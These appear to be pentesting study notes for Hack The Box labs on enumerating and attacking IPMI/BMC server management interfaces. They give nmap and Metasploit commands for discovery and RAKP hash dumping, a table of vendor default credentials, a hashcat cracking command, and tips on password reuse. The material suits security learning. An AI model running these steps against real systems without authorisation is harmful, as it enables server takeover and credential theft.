# IPMI

> [!note] 🚨 **ipmi**
> IPMI enumeration notes.

> [!note] 🚨 IPMI (Intelligent Platform Management Interface)
> IPMI is the “emergency door” to server hardware. It enables out-of-band management even if the OS is crashed, powered off, or not installed.

> [!note] 🛰️ Port / component
> **Port:** 623/UDP  
> **Key component:** **BMC (Baseboard Management Controller)** with its own IP and MAC, separate from the host OS.

> [!tip] 🧠 What it does / Why it matters
> **What it does:** Hardware-level remote management (power, console, virtual media).  
> **Why it matters:** If you compromise the BMC, you can often gain full control of the server lifecycle.

## Why It’s a Pentesting Goldmine

- **Independence:** Works regardless of CPU/OS state.
- **Control:** Compromising IPMI/BMC can allow:
    - Power cycling (reboot/shutdown)
    - **Serial-over-LAN** console access
    - Mounting a remote ISO to reinstall OS with your own creds
    - Real-time screen access (KVM)

---

## 🛠️ Service Enumeration & Footprinting

### 1) Nmap Identification (UDP Scan)

```bash
sudo nmap -sU -p 623 --script ipmi-version [IP]
```

### 2) Metasploit Discovery (Sweeping Ranges)

```text
use auxiliary/scanner/ipmi/ipmi_version
set RHOSTS [IP_Range]
run
```

---

## 📋 Common Default Credentials

| Vendor | Default username | Default password |
| --- | --- | --- |
| Dell iDRAC | `root` | `calvin` |
| HP iLO | `Administrator` | Random 8-char string (often on a physical tag) |
| Supermicro | `ADMIN` | `ADMIN` |
| Oracle/Sun | `root` | `changeme` |

---

> [!danger] ⚠️ IPMI 2.0 “Unfixable” issue: RAKP hash disclosure
> You can often capture a salted hash for any username and crack it offline.

## 📄 RAKP (Remote Authenticated Key Exchange Protocol)

- **The flaw:** server returns a salted SHA1/MD5 hash *before* the client proves it knows the password.
- **The attack:** request auth for a target user (e.g., `root`, `ADMIN`), capture the hash, crack offline.

### Dump Hashes with Metasploit

```text
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS [IP]
run
```

### Crack with Hashcat (Mode 7300)

```bash
hashcat -m 7300 ipmi_hash.txt /usr/share/wordlists/rockyou.txt
```

---

> [!tip] 🔍 Pro-Tips for HTB labs

1. **Check for web interfaces:** many BMCs also expose HTTP/HTTPS on 80/443 for easier “virtual console” access.
2. **Password reuse:** if you crack an IPMI hash, immediately try it on SSH/RDP for the main host.
3. **Vendor identification:** use MAC address OUIs to identify vendor and prioritize default creds.

